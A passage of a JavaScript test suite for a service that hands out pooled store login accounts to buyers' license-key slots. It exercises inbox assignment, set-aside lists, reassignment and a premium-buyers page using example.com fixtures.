    const dup = await send(ibLink, { action: "inbox-rename", inbox: C, name: "BUYERS-INBOX@example.com" });
    assert.ok(unescape(await dup.text()).includes('<p class="err">You have an inbox named BUYERS-INBOX@example.com already.</p>'));
    assert.equal(dbRows(`SELECT name FROM account_inboxes WHERE id = '${C}'`)[0].name, "mine-c@example.com");
    assert.equal(ibDone((await ibPost({ action: "inbox-mine", inbox: C, mine: "0" })).location), "mine-c@example.com is For buyers now: buyers' slots get its free accounts.");
    assert.equal(ibDone((await ibPost({ action: "inbox-mine", inbox: C, mine: "1" })).location),
      "mine-c@example.com is Only mine now: only your own FAFO's slots get its accounts. One is with a buyer, who keeps it until it's given back.");
    assert.equal(ibErr((await ibPost({ action: "inbox-mine", inbox: "gone", mine: "1" })).location), "That inbox isn't there any more.");
  });
  await test("an Only mine account's email edit keeps its inbox (in one go), and buyers still never get it", async () => {
    const C = ibIds["mine-b@example.com"];
    sqlRun("UPDATE accounts SET key_hash = 'held-2' WHERE store = '*' AND key_hash IS NULL");
    assert.equal(ibDone((await ibAdd(C, ["ibx.e1@example.com:Pw-e1"])).location), "Added 1 to your list, in mine-c@example.com.");
    const r = await ibPost({ action: "save", store: "*", email: "ibx.e1@example.com", new_email: "ibx.e2@example.com", password: "" });
    assert.equal(ibDone(r.location), "Changed ibx.e1@example.com to ibx.e2@example.com on your list.");
    assert.deepEqual([inboxNameOf("ibx.e2@example.com"), inboxNameOf("ibx.e1@example.com")], ["mine-c@example.com", null], "its inbox went with it");
    const b = await ibBatch(owenKey, "Owen", ["Owen F"]);
    assert.deepEqual(b.d.accounts, { Target: { asked: 1, got: 0 } }, "the only free one is Only mine");
    assert.ok(b.m.content.includes("only in your Only mine inboxes"), b.m.content);
    // Pokémon Center too.
    const before = webhookPosts.length;
    const pc = await fetchOnce(BASE + "/submissions", { method: "POST", headers: { authorization: "Bearer " + owenKey, "content-type": "application/json" },
      body: JSON.stringify({ files: [pcFile(["Owen G"])], name: "Owen", slots: 1, batch: "ib" + rid(), stores: [{ name: "Pokémon Center", n: 1, seller: 1 }] }) });
    assert.equal(pc.status, 200, await pc.clone().text());
    assert.deepEqual((await pc.json()).accounts, { "Pokémon Center": { asked: 1, got: 0 } });
    assert.ok(batchPost(before).content.includes("only in your Only mine inboxes"), batchPost(before).content);
    assert.equal(dbRows("SELECT key_hash FROM accounts WHERE store = '*' AND email_norm = 'ibx.e2@example.com'")[0].key_hash, null, "still free");
  });
  await test("a buyer's slot never gets a store's own row from before whose email is Only mine on the list", async () => {
    sqlRun(`INSERT INTO accounts (store, email, email_norm, password, added_at, offer_id) VALUES ('target', 'ibx.e2@example.com', 'ibx.e2@example.com', 'Pw-old', ${Date.now()}, 'legacy-test')`);
    const b = await ibBatch(owenKey, "Owen", ["Owen H"]);
    assert.deepEqual(b.d.accounts, { Target: { asked: 1, got: 0 } }, "not through Target's own list either");
    assert.equal(dbRows("SELECT key_hash FROM accounts WHERE store = 'target' AND email_norm = 'ibx.e2@example.com'")[0].key_hash, null);
    sqlRun("DELETE FROM accounts WHERE store = 'target' AND email_norm = 'ibx.e2@example.com'");
  });
  await test("with no FAFO sending order alerts, no slot gets an Only mine account, the owner's neither", async () => {
    sqlRun("UPDATE alert_senders SET status = 'held-for-inbox-test' WHERE status = 'allowed'");
    try {
      const p = await ibPage();
      assert.ok(p.includes("No FAFO sends order alerts yet, so no slot gets the accounts in your Only mine inboxes"), "the page says so");
      const b = await ibBatch(bobKey, "Owner", ["Mo Seven"]);
      assert.deepEqual(b.d.accounts, { Target: { asked: 1, got: 0 } });
    } finally { sqlRun("UPDATE alert_senders SET status = 'allowed' WHERE status = 'held-for-inbox-test'"); }
    const b = await ibBatch(bobKey, "Owner", ["Mo Eight"]);
    assert.deepEqual(b.d.accounts, { Target: { asked: 1, got: 1 } }, "the owner's again once it sends them");
    assert.equal(b.emails[0], "ibx.e2@example.com");
  });
  await test("an account removed from an Only mine inbox and added again goes in the inbox it's added to", async () => {
    const [A, C] = [ibIds["buyers-inbox@example.com"], ibIds["mine-b@example.com"]];
    await ibAdd(C, ["ibx.r1@example.com:Pw-r1"]);
    assert.equal(inboxNameOf("ibx.r1@example.com"), "mine-c@example.com");
    const rm = await sendRaw(ibLink, { action: "remove", email: "ibx.r1@example.com" });
    assert.equal(rm.status, 303);
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM account_inbox_of WHERE email_norm = 'ibx.r1@example.com'")[0].n, 0, "its inbox row went with it");
    assert.equal(ibDone((await ibAdd(A, ["ibx.r1@example.com:Pw-r1"])).location), "Added 1 to your list, in buyers-inbox@example.com.");
    assert.equal(inboxNameOf("ibx.r1@example.com"), "buyers-inbox@example.com");
  });
  await test("a new Only mine inbox taking the accounts with no inbox says which ones buyers keep", async () => {
    const A = ibIds["buyers-inbox@example.com"];
    const given = dbRows("SELECT email_norm FROM accounts WHERE store = '*' AND key_hash = 'held-2' AND email_norm LIKE 'ibx.%' ORDER BY email_norm LIMIT 1")[0].email_norm;
    await ibPost({ action: "move-inbox", email: given, to_inbox: "none" });
    await ibPost({ action: "move-inbox", email: "ibx.r1@example.com", to_inbox: "none" });
    const r = await ibPost({ action: "inbox-new", name: "mine-d@example.com", kind: "mine", adopt: "1" });
    assert.equal(ibDone(r.location), "Made mine-d@example.com, an Only mine inbox: only your own FAFO's slots get its accounts. Put the 2 accounts that had no inbox in it. One is with a buyer, who keeps it until it's given back.");
    const p = await ibAfter(r.location);
    const c = dbRows(`SELECT COUNT(*) AS n, SUM(key_hash IS NULL) AS free, SUM(key_hash IS NULL AND NOT (store = '*' AND EXISTS (SELECT 1 FROM account_inbox_of i
      JOIN account_inboxes b ON b.id = i.inbox_id WHERE i.email_norm = accounts.email_norm AND b.mine = 1))) AS buyers FROM accounts WHERE COALESCE(offer_id, '') NOT LIKE 'reuse:%'`)[0];
    assert.ok(c.buyers < c.free, "some free ones are Only mine");
    assert.ok(p.includes(`<p class="who">${c.n} accounts, ${c.free} free (${c.buyers} for buyers)</p>`), "the free ones buyers can get: " + JSON.stringify(c));
    const D = dbRows("SELECT id FROM account_inboxes WHERE name = 'mine-d@example.com'")[0].id;
    for (const e of [given, "ibx.r1@example.com"]) await ibPost({ action: "move-inbox", email: e, to_inbox: A });
    assert.equal(ibDone((await ibPost({ action: "inbox-delete", inbox: D })).location), "Deleted mine-d@example.com.");
    sqlRun("UPDATE accounts SET key_hash = NULL WHERE key_hash = 'held-2'");
  });
  await test("an account and its inbox go on the list together or not at all (Add, and an email edit)", async () => {
    const C = ibIds["mine-b@example.com"];
    // The inbox write fails (a trigger in the local database): the account mustn't be left on the list without it, For buyers.
    sqlRun("CREATE TRIGGER ibx_test_fail BEFORE INSERT ON account_inbox_of WHEN NEW.email_norm = 'ibx.t1@example.com' BEGIN SELECT RAISE(ABORT, 'test'); END");
    try {
      const r = await sendRaw(ibLink, { action: "add", inbox: C, accounts: "ibx.t1@example.com:Pw-t1" });
      assert.notEqual(r.status, 303, "not added");
      assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts WHERE email_norm = 'ibx.t1@example.com'")[0].n, 0, "nor on the list without its inbox");
    } finally { await dropTriggerVerified("ibx_test_fail"); }
    assert.equal(ibDone((await ibAdd(C, ["ibx.t1@example.com:Pw-t1"])).location), "Added 1 to your list, in mine-c@example.com.");
    sqlRun("CREATE TRIGGER ibx_test_fail2 BEFORE UPDATE ON account_inbox_of WHEN NEW.email_norm = 'ibx.t2@example.com' BEGIN SELECT RAISE(ABORT, 'test'); END");
    try {
      const page = unescape(await (await send(ibLink, { action: "save", store: "*", email: "ibx.t1@example.com", new_email: "ibx.t2@example.com", password: "" })).text());
      assert.ok(page.includes("It changed meanwhile"), page.slice(0, 2000));
      assert.deepEqual(dbRows("SELECT email_norm FROM accounts WHERE email_norm IN ('ibx.t1@example.com', 'ibx.t2@example.com')"), [{ email_norm: "ibx.t1@example.com" }], "the email stayed");
      assert.equal(inboxNameOf("ibx.t1@example.com"), "mine-c@example.com", "and so did its inbox");
    } finally { await dropTriggerVerified("ibx_test_fail2"); }
  });
  await test("Reassign tells a buyer's why: the only free ones are Only mine (the old ones put back too)", async () => {
    const [A, C] = [ibIds["buyers-inbox@example.com"], ibIds["mine-b@example.com"]];
    sqlRun("UPDATE accounts SET key_hash = 'held-3' WHERE store = '*' AND key_hash IS NULL");
    const x = masterFor("Owen A")[0], y = masterFor("Owen B")[0];
    for (const e of [x.email_norm, y.email_norm]) await ibPost({ action: "move-inbox", email: e, to_inbox: C });
    await ibAdd(A, ["ibx.f1@example.com:Pw-f1"]);
    const r = await postPairs(ibLink, [["action", "do-reassign"], ["email", x.email_norm], ["email", y.email_norm], ["how", "list"], ["old", "free"]], "manual");
    assert.equal(r.status, 303); const loc = r.headers.get("location"); await r.text();
    assert.equal(masterFor("Owen A")[0].email, "ibx.f1@example.com", "the one For buyers account");
    assert.ok(ibErr(loc).includes(`${y.email} got no new account: the only free ones left are in your Only mine inboxes, which buyers never get.`), ibErr(loc));
    assert.equal(masterFor("Owen B")[0].email, y.email, "unchanged");
    const back = dbRows(`SELECT key_hash FROM accounts WHERE store = '*' AND email_norm = '${x.email_norm}'`)[0];
    assert.equal(back.key_hash, null, "the old one is back, free, in its Only mine inbox");
    assert.equal(inboxNameOf(x.email_norm), "mine-c@example.com");
    sqlRun("UPDATE accounts SET key_hash = NULL WHERE key_hash = 'held-3'");
  });
  await test("an inbox page with no free accounts says what switching does", async () => {
    sqlRun("UPDATE accounts SET key_hash = 'held-4' WHERE store = '*' AND key_hash IS NULL AND email_norm IN (SELECT email_norm FROM account_inbox_of WHERE inbox_id = '" + ibIds["mine-b@example.com"] + "')");
    const p = await ibPage({ action: "inbox", inbox: ibIds["mine-b@example.com"] });
    assert.ok(p.includes("It has no free accounts now: making it For buyers lets buyers' slots get the ones that come free later."), p.slice(0, 2500));
    sqlRun("UPDATE accounts SET key_hash = NULL WHERE key_hash = 'held-4'");
  });
  await test("Reassign asks what happens to the old account, and can set it aside on Account disabled or Need to generate", async () => {
    const [A, C] = [ibIds["buyers-inbox@example.com"], ibIds["mine-b@example.com"]];
    sqlRun("UPDATE accounts SET key_hash = 'held-5' WHERE store = '*' AND key_hash IS NULL");
    await ibAdd(A, ["ibx.d1@example.com:Pw-d1", "ibx.d2@example.com:Pw-d2"]);
    const x = masterFor("Owen A")[0], y = masterFor("Owen B")[0];
    const ask = await ibPage({ action: "reassign", email: x.email_norm });
    for (const v of ["disabled", "generate", "free", "remove"]) assert.ok(ask.includes(`<input type="radio" name="old" value="${v}" required>`), v + ": " + ask.slice(0, 3000));
    assert.ok(ask.includes("Account disabled: put it on my Account disabled list") && ask.includes("Need to generate: put it on my Need to generate list"));
    const none = unescape(await (await send(ibLink, { action: "do-reassign", email: x.email_norm, how: "list" })).text());
    assert.ok(none.includes('<p class="err">Pick what happens to the old account.</p>'), "a pick is needed");
    assert.equal(masterFor("Owen A")[0].email, x.email, "unchanged");
    const r1 = await ibPost({ action: "do-reassign", email: x.email_norm, how: "list", old: "disabled" });
    assert.match(ibDone(r1.location), new RegExp(`in place of ${x.email.replace(/[.]/g, "\\.")}, which went on your Account disabled list\\.`));
    assert.match(masterFor("Owen A")[0].email, /^ibx\.d[12]@example\.com$/);
    assert.deepEqual(dbRows(`SELECT email, password, list, inbox_id, from_last4, from_profile FROM accounts_aside WHERE email_norm = '${x.email_norm}'`),
      [{ email: x.email, password: x.password, list: "disabled", inbox_id: A, from_last4: x.key_last4, from_profile: "Owen A" }], "set aside with its password, inbox and whose it was");
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM accounts WHERE email_norm = '${x.email_norm}'`)[0].n, 0, "off the list");
    assert.equal(inboxNameOf(x.email_norm), null, "and its inbox row");
    await ibPost({ action: "do-reassign", email: y.email_norm, how: "list", old: "generate" });
    assert.deepEqual(dbRows(`SELECT list, inbox_id FROM accounts_aside WHERE email_norm = '${y.email_norm}'`), [{ list: "generate", inbox_id: C }]);
    const p = await ibAfter(r1.location);
    assert.ok(p.includes('<section class="store" data-store="aside:disabled"><h3><input type="checkbox" class="all js" hidden data-store="aside:disabled" aria-label="Tick every account on Account disabled"> Account disabled <span class="tag off">Not given out</span> <span class="count">1</span></h3>'), p.slice(-6000));
    assert.ok(p.includes(`value="aside:generate ${y.email_norm}"`) && p.includes(`<td class="em">${y.email}</td>`), "Need to generate's section");
    assert.ok(p.includes(`was with license …${y.key_last4}, Owen B · inbox mine-c@example.com`), "whose it was, and its inbox");
    assert.ok(p.includes('<option value="disabled">Account disabled</option><option value="generate">Need to generate</option><option value="back">Back on my list</option></select><button type="submit" class="ed" name="action" value="aside">Apply</button>'));
    assert.deepEqual((await ibAdmin()).aside, { disabled: 1, generate: 1 });
  });
  await test("a free account goes on a list of its own from the bar or its Edit page; a buyer's stays; the lists switch", async () => {
    const A = ibIds["buyers-inbox@example.com"], given = masterFor("Owen A")[0];
    await ibAdd(A, ["ibx.d3@example.com:Pw-d3", "ibx.d4@example.com:Pw-d4"]);
    const r = await postPairs(ibLink, [["action", "aside"], ["aside_to", "generate"], ["pick", "* ibx.d3@example.com"], ["pick", `* ${given.email_norm}`]], "manual");
    assert.equal(r.status, 303); const loc = r.headers.get("location"); await r.text();
    assert.equal(ibDone(loc), "Put ibx.d3@example.com on your Need to generate list: no slot gets it.");
    assert.equal(ibErr(loc), `${given.email} is with a buyer: Reassign it, and pick Need to generate for the old one there.`);
    assert.equal(dbRows("SELECT list FROM accounts_aside WHERE email_norm = 'ibx.d3@example.com'")[0].list, "generate");
    assert.equal(masterFor("Owen A")[0].email, given.email, "the buyer's stays");
    const ed = await ibPage({ action: "edit", store: "*", email: "ibx.d4@example.com" });
    assert.ok(ed.includes("<h3>Doesn't work?</h3>") && ed.includes('<input type="hidden" name="aside_to" value="disabled"><button class="no" type="submit" name="action" value="aside">Account disabled</button>'), ed.slice(0, 4000));
    assert.equal(ibDone((await ibPost({ action: "aside", email: "ibx.d4@example.com", aside_to: "disabled" })).location), "Put ibx.d4@example.com on your Account disabled list: no slot gets it.");
    const sw = await postPairs(ibLink, [["action", "aside"], ["aside_to", "disabled"], ["pick", "aside:generate ibx.d3@example.com"]], "manual");
    assert.equal(ibDone(sw.headers.get("location")), "Moved ibx.d3@example.com to your Account disabled list."); await sw.text();
    assert.equal(dbRows("SELECT list FROM accounts_aside WHERE email_norm = 'ibx.d3@example.com'")[0].list, "disabled");
    // Buyers' batches never get one set aside: every other free account is held.
    const b = await ibBatch(owenKey, "Owen", ["Owen L"]);
    assert.deepEqual(b.d.accounts, { Target: { asked: 1, got: 0 } });
    // Copy email:password copies them, from their lists.
    const cp = await postPairs(ibLink, [["action", "copy"], ["pick", "aside:disabled ibx.d3@example.com"], ["pick", "aside:disabled ibx.d4@example.com"]]);
    assert.deepEqual((await cp.json()).lines, ["ibx.d3@example.com:Pw-d3", "ibx.d4@example.com:Pw-d4"]);
  });
  await test("Back on my list puts one back free in its inbox; adding its email again with a new password does too", async () => {
    const A = ibIds["buyers-inbox@example.com"];
    const [x] = dbRows("SELECT email, email_norm, inbox_id FROM accounts_aside WHERE list = 'disabled' AND from_profile = 'Owen A'");
    const r = await ibPost({ action: "aside", email: x.email_norm, aside_to: "back" });
    assert.equal(ibDone(r.location), `Put ${x.email} back on your list, free, in the inbox it was in.`);
    assert.deepEqual(dbRows(`SELECT key_hash FROM accounts WHERE store = '*' AND email_norm = '${x.email_norm}'`), [{ key_hash: null }]);
    assert.equal(inboxNameOf(x.email_norm), "buyers-inbox@example.com");
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM accounts_aside WHERE email_norm = '${x.email_norm}'`)[0].n, 0);
    assert.ok(new URLSearchParams(r.location.split("?")[1]).getAll("tick").includes(`* ${x.email_norm}`), "ticked, for Copy");
    // Need to generate's account, generated again: pasted in Add with its new password.
    const [y] = dbRows("SELECT email, email_norm FROM accounts_aside WHERE list = 'generate'");
    const add = await ibAdd(A, [`${y.email}:New-Pw-9`]);
    assert.equal(ibDone(add.location), "Added 1 to your list, in buyers-inbox@example.com. 1 was set aside (Account disabled or Need to generate), and is back on your list with the password typed.");
    assert.deepEqual(dbRows(`SELECT password, key_hash FROM accounts WHERE store = '*' AND email_norm = '${y.email_norm}'`), [{ password: "New-Pw-9", key_hash: null }]);
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM accounts_aside WHERE email_norm = '${y.email_norm}'`)[0].n, 0);
    assert.equal(ibErr((await ibPost({ action: "aside", aside_to: "back" })).location), "Tick the accounts first.");
    assert.equal(ibErr((await ibPost({ action: "aside", email: "ibx.d4@example.com" })).location), "Pick where they go.");
  });
  await test("set aside stays set aside: no rename onto one, no list from an inherited key, no stale Back, no inbox delete under one, no older store row", async () => {
    const A = ibIds["buyers-inbox@example.com"];
    await ibAdd(A, ["ibx.d5@example.com:Pw-d5"]);
    const ren = unescape(await (await send(ibLink, { action: "save", store: "*", email: "ibx.d5@example.com", new_email: "ibx.d3@example.com", password: "" })).text());
    assert.ok(ren.includes("ibx.d3@example.com is on your Account disabled list: use Back on my list there, or Add it with its password."), ren.slice(0, 2500));
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts WHERE email_norm = 'ibx.d3@example.com'")[0].n, 0, "not on the list as well");
    assert.equal(ibErr((await ibPost({ action: "aside", email: "ibx.d5@example.com", aside_to: "toString" })).location), "Pick where they go.");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts_aside WHERE email_norm = 'ibx.d5@example.com'")[0].n, 0, "nothing set aside on a list no section shows");
    const al = await postPairs(ibLink, [["action", "aside"], ["aside_to", "disabled"], ["pick", "aside:disabled ibx.d3@example.com"]], "manual");
    assert.equal(ibDone(al.headers.get("location")), "ibx.d3@example.com was on your Account disabled list already."); await al.text();
    assert.equal(ibErr((await ibPost({ action: "aside", email: "ibx.gone@example.com", aside_to: "back" })).location), "ibx.gone@example.com isn't set aside any more.", "a Back button for one removed meanwhile");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts WHERE email_norm = 'ibx.gone@example.com'")[0].n, 0);
    // An inbox an account set aside was in can't be deleted: it would come back For buyers.
    await ibPost({ action: "inbox-new", name: "spare2@example.com", kind: "mine" });
    const S = dbRows("SELECT id FROM account_inboxes WHERE name = 'spare2@example.com'")[0].id;
    await ibAdd(S, ["ibx.d6@example.com:Pw-d6"]);
    await ibPost({ action: "aside", email: "ibx.d6@example.com", aside_to: "generate" });
    assert.equal(ibErr((await ibPost({ action: "inbox-delete", inbox: S })).location),
      "1 account set aside (Account disabled or Need to generate) was in spare2@example.com, and would come back in No inbox, for buyers: remove it, or put it back on your list and move it, first.");
    assert.ok((await ibPage({ action: "inbox", inbox: S })).includes("1 account set aside (Account disabled or Need to generate) was in it"));
    // A free row from before on Target's own list with the email of one set aside never goes to a slot.
    sqlRun(`INSERT INTO accounts (store, email, email_norm, password, added_at, offer_id) VALUES ('target', 'ibx.d6@example.com', 'ibx.d6@example.com', 'Pw-old', ${Date.now()}, 'legacy-test')`);
    sqlRun("UPDATE accounts SET key_hash = 'held-5' WHERE store = '*' AND key_hash IS NULL");
    const b = await ibBatch(owenKey, "Owen", ["Owen M"]);
    assert.deepEqual(b.d.accounts, { Target: { asked: 1, got: 0 } });
    assert.ok(!b.m.content.includes("limit"), "not for the license's limit: " + b.m.content);
    assert.equal(dbRows("SELECT key_hash FROM accounts WHERE store = 'target' AND email_norm = 'ibx.d6@example.com'")[0].key_hash, null);
    sqlRun("DELETE FROM accounts WHERE store = 'target' AND email_norm = 'ibx.d6@example.com'");
    await sendRaw(ibLink, { action: "remove", email: "ibx.d6@example.com" });
    assert.equal(ibDone((await ibPost({ action: "inbox-delete", inbox: S })).location), "Deleted spare2@example.com.");
  });
  await test("Remove takes one off its set-aside list, and FAFO's Remove accounts shows and removes them too", async () => {
    const ask = await ibPage({ action: "ask", email: "ibx.d4@example.com" });
    assert.ok(ask.includes("On your Account disabled list"), ask.slice(0, 2500));
    const rm = await sendRaw(ibLink, { action: "remove", email: "ibx.d4@example.com" });
    assert.equal(ibDone(rm.location), "Took ibx.d4@example.com off your list.");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts_aside WHERE email_norm = 'ibx.d4@example.com'")[0].n, 0);
    const before = webhookPosts.length;
    const r = await slots("/accounts/remove", bobKey, { emails: ["ibx.d3@example.com"], name: "Owner" });
    assert.equal(r.status, 200, await r.clone().text());
    await new Promise((ok) => setTimeout(ok, 400));
    const link = removalLink(webhookPosts.slice(before).at(-1).content); assert.ok(link);
    const page = unescape(await (await fetchOnce(link)).text());
    assert.ok(page.includes("<strong>ibx.d3@example.com</strong>: on your Account disabled list"), page.slice(0, 3000));
    const done = unescape(await (await fetchOnce(link.split("?")[0], { method: "POST", body: new URLSearchParams({ t: new URL(link).searchParams.get("t"), action: "remove" }) })).text());
    assert.ok(done.includes("Took 1 off your list."), done.slice(0, 2500));
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts_aside WHERE email_norm = 'ibx.d3@example.com'")[0].n, 0);
    sqlRun("UPDATE accounts SET key_hash = NULL WHERE key_hash = 'held-5'");
  });
  await test("cleanup: the inboxes and the accounts these tests added go; the list is as it was", async () => {
    for (const q of ["DELETE FROM accounts WHERE email_norm LIKE 'ibx.%'", "DELETE FROM accounts_aside", "UPDATE accounts SET key_hash = NULL WHERE key_hash IN ('held-for-inbox-test', 'held-2', 'held-5')",
      "DELETE FROM account_inbox_of", "DELETE FROM account_inboxes", "DELETE FROM account_stock WHERE store = '*'", `DELETE FROM slot_limits WHERE key_hash = '${bobHash}'`]) sqlRun(q);
    for (const x of ibStock0) sqlRun(`INSERT INTO account_stock (store, low_at, empty_at) VALUES ('*', ${x.low_at ?? "NULL"}, ${x.empty_at ?? "NULL"})`);
    for (const x of ibLimit0) sqlRun(`INSERT INTO slot_limits (key_hash, slot_limit, updated_at) VALUES ('${x.key_hash}', ${x.slot_limit}, ${x.updated_at})`);
    const p = await ibPage();
    assert.ok(p.includes("Until you make one, every account is for buyers.") && !p.includes('name="to_inbox"'));
  });

  console.log("\nPremium buyers (app 1.9.127)");
  // Bob's FAFO sends order alerts now (above), so it's the owner's here.
  const { createHash } = await import("node:crypto");
  const hashOf = (k) => createHash("sha256").update("pvlt:" + k.toUpperCase().replace(/[^A-Z0-9]/g, "")).digest("hex");
  const premiumAsk = async (key) => { const r = await getAuth("/premium", key); assert.equal(r.status, 200); assert.equal(r.headers.get("cache-control"), "no-store"); return r.json(); };
  const premiumOf = async (key) => (await premiumAsk(key)).premium;
  const premiumLinkIn = (content) => (content.match(/\((http[^)]+\/premium\/list\/[^)]+)\)/) || [])[1];
  const premiumPost = async (link, body) => { const r = await fetch(link.split("?")[0], { method: "POST", body: new URLSearchParams({ t: new URL(link).searchParams.get("t"), ...body }) }); return { status: r.status, text: unescape(await r.text()) }; };
  let premiumLink;
  await test("premium: a license is needed; no buyer is premium to start, but the FAFO that sends order alerts is", async () => {
    assert.equal((await fetch(BASE + "/premium")).status, 401);
    assert.equal((await getAuth("/premium", "PVLT-NOPE-NOPE-NOPE-NOPE")).status, 401);
    assert.equal(await premiumOf(ginaKey), false);
    assert.equal(await premiumOf(frankKey), false, "it stopped sending alerts above");
    assert.deepEqual(await premiumAsk(bobKey), { premium: true, owner: true }, "the license that sends order alerts: the owner's");
    assert.deepEqual(await premiumAsk(ginaKey), { premium: false, owner: false });
    assert.equal((await fetch(BASE + "/premium", { method: "OPTIONS" })).status, 204);
  });
  await test("asking for the Premium buyers page posts its link to the channel; the page lists every buyer", async () => {
    assert.equal((await slots("/premium/list", null, {})).status, 401);
    const before = webhookPosts.length;
    const r = await slots("/premium/list", bobKey, { name: "Owner" });
    assert.equal(r.status, 200); assert.deepEqual(await r.json(), { status: "sent" });
    assert.equal(webhookPosts.length, before + 1);
    const m = webhookPosts.at(-1).content;
    assert.match(m, /^⭐ \*\*Premium buyers\*\*\nAsked by \*\*Owner\*\* · @bob · license …\w{4}\n\[Choose who's premium\]\(http[^)]+\/premium\/list\/[A-Za-z0-9_-]+\?t=[A-Za-z0-9_-]+\) · the link works for 24 hours$/, m);
    premiumLink = premiumLinkIn(m); assert.ok(premiumLink);
    const p = await fetch(premiumLink), text = unescape(await p.text());
    assert.equal(p.status, 200); assert.equal(p.headers.get("cache-control"), "no-store");
    const lics = dbRows("SELECT username FROM licenses WHERE revoked_at IS NULL");
    assert.ok(lics.length > 3);
    for (const l of lics) assert.ok(text.includes(`<td class="em">@${l.username}`), "every buyer: " + l.username);
    assert.ok(text.includes("Premium · your FAFO (it sends order alerts)"), "the owner's own FAFO");
    assert.ok(text.includes(`0 of ${lics.length - 1} buyers are premium`), "the count: buyers only, not the owner's own FAFO");
    assert.ok(/<tr data-q="@bob[^"]* premium · your fafo \(it sends order alerts\)">/.test(text) && /<tr data-q="@gina[^"]* standard">/.test(text), "searched by what it shows: premium or standard, so \"premium\" doesn't find the rest");
    assert.ok(/<td>Standard<\/td>/.test(text) && !text.includes("Not premium"), "a buyer who isn't premium reads Standard");
    assert.ok(text.includes('sessionStorage.setItem(KEY, f.value)'), "the search is kept for the tab");
    assert.ok(!text.includes(ginaKey) && !text.includes(bobKey), "never a whole license key");
    assert.ok(text.includes('<input type="search" id="find"'), "a search box");
    assert.equal((await fetch(premiumLink.replace(/t=[^&]+/, "t=wrong"))).status, 404, "a wrong token");
    assert.equal((await fetch(premiumLink.replace(/\/premium\/list\/[^?]+/, "/premium/list/nope1234"))).status, 404, "a wrong id");
    assert.equal((await fetch(premiumLink, { method: "PUT" })).status, 405);
  });
  await test("Make premium and Remove premium change what that buyer's FAFO is told", async () => {
    const g = hashOf(ginaKey);
    const made = await premiumPost(premiumLink, { action: "grant", key: g });
    assert.equal(made.status, 200); assert.ok(made.text.includes("@gina is premium now."), made.text.slice(0, 400));
    assert.deepEqual(await premiumAsk(ginaKey), { premium: true, owner: false }, "premium, not the owner");
    assert.equal(await premiumOf(frankKey), false, "only that buyer");
    assert.ok(/1 of \d+ buyers is premium/.test(made.text), "the count follows");
    assert.equal((await premiumPost(premiumLink, { action: "grant", key: g })).status, 200, "again changes nothing");
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM premium WHERE key_hash = '${g}'`)[0].n, 1);
    const gone = await premiumPost(premiumLink, { action: "remove", key: g });
    assert.ok(gone.text.includes(`License …${ginaKey.slice(-4)} isn't premium any more.`));
    assert.equal(await premiumOf(ginaKey), false);
    const bad = await premiumPost(premiumLink, { action: "grant", key: "0".repeat(64) });
    assert.ok(bad.text.includes("That license isn't on the list any more."), "only a license on the list");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM premium")[0].n, 0);
    assert.equal((await premiumPost(premiumLink.replace(/t=[^&]+/, "t=wrong"), { action: "grant", key: g })).status, 404, "no change with a wrong token");
    assert.equal(await premiumOf(ginaKey), false);
  });
  await test("a key made by hand is made premium by its key; anything else isn't", async () => {
    const r = await premiumPost(premiumLink, { action: "add", license: GH_KEY.toLowerCase() });
    assert.ok(r.text.includes(`License …${GH_KEY.slice(-4)} is premium now.`), r.text.slice(0, 400));
    assert.equal(await premiumOf(GH_KEY), true);
    assert.ok(r.text.includes("Key made by hand") && r.text.includes(`License …${GH_KEY.slice(-4)}, made by hand`), "listed");
    assert.ok(/1 of \d+ buyers is premium/.test(r.text), "and counted");
    assert.ok((await premiumPost(premiumLink, { action: "add", license: "PVLT-NOPE-NOPE-NOPE-NOPE" })).text.includes("FAFO doesn't know that license key, or it was turned off."));
    assert.ok((await premiumPost(premiumLink, { action: "add", license: "hello" })).text.includes("That isn't a license key."));
    const off = await premiumPost(premiumLink, { action: "remove", key: hashOf(GH_KEY) });
    assert.ok(off.text.includes(`License …${GH_KEY.slice(-4)} isn't premium any more.`));
    assert.equal(await premiumOf(GH_KEY), false);
  });
  await test("a premium license that's turned off shows as turned off, isn't counted, and its FAFO isn't premium", async () => {
    const offKey = dbRows("SELECT license_key FROM licenses WHERE username = 'quinn' AND revoked_at IS NULL")[0].license_key, offHash = hashOf(offKey);
    assert.ok((await premiumPost(premiumLink, { action: "grant", key: offHash })).text.includes("@quinn is premium now."));
    assert.equal(await premiumOf(offKey), true);
    await admin("/admin/revoke", { key: offKey });
    assert.equal((await getAuth("/premium", offKey)).status, 401, "a turned-off license isn't told premium");
    const t = unescape(await (await fetch(premiumLink)).text());
    assert.ok(/<td class="em">@quinn[^<]*<br><span[^>]*>License …\w{4}, issued [\d-]+<\/span><\/td><td style="color:#ff8a80">License turned off<\/td>/.test(t), "named, and turned off: not a key made by hand");
    assert.ok(/<tr data-q="@quinn[^"]* license turned off">/.test(t), "searched by what it shows");
    assert.ok(/0 of \d+ buyers are premium/.test(t), "not counted");
    assert.ok(!(await premiumPost(premiumLink, { action: "grant", key: offHash })).text.includes("is premium now"), "can't be made premium while off");
    const gone = await premiumPost(premiumLink, { action: "remove", key: offHash });
    assert.ok(gone.text.includes(`License …${offKey.slice(-4)} isn't premium any more.`) && !/@quinn[^<]*<br>/.test(gone.text), "Remove premium takes it off the page");
    await admin("/admin/restore", { key: offKey });
    assert.equal(await premiumOf(offKey), false, "turned back on, it's not premium once removed");
  });
  await test("the owner's admin view lists the premium licenses; the link lasts 24 hours and 10 are asked a day", async () => {
    await premiumPost(premiumLink, { action: "grant", key: hashOf(ginaKey) });
    const d = await (await admin("/admin/premium")).json();
    assert.deepEqual(d.premium.map((x) => [x.key_last4, x.username]), [[ginaKey.slice(-4), "gina"]]);
    assert.deepEqual(d.alertSender, { key_last4: bobKey.slice(-4), username: "bob" });
    assert.equal((await fetch(BASE + "/admin/premium")).status, 401);
    const id = premiumLink.match(/\/premium\/list\/([^?]+)/)[1];
